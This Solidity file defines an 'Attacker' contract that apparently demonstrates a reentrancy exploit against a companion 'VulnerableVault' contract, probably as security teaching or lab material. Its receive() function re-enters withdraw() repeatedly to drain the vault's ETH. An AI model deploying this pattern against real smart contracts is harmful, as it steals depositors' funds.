// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

import {VulnerableVault} from "./VulnerableVault.sol";

contract Attacker {
    VulnerableVault public immutable vault;

    constructor(address payable vaultAddress) {
        vault = VulnerableVault(vaultAddress);
    }

    function attack() external payable {
        require(msg.value > 0, "Need ETH");

        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        uint256 vaultBalance = address(vault).balance;

        if (vaultBalance >= 1 ether) {
            vault.withdraw();
        }
    }
}
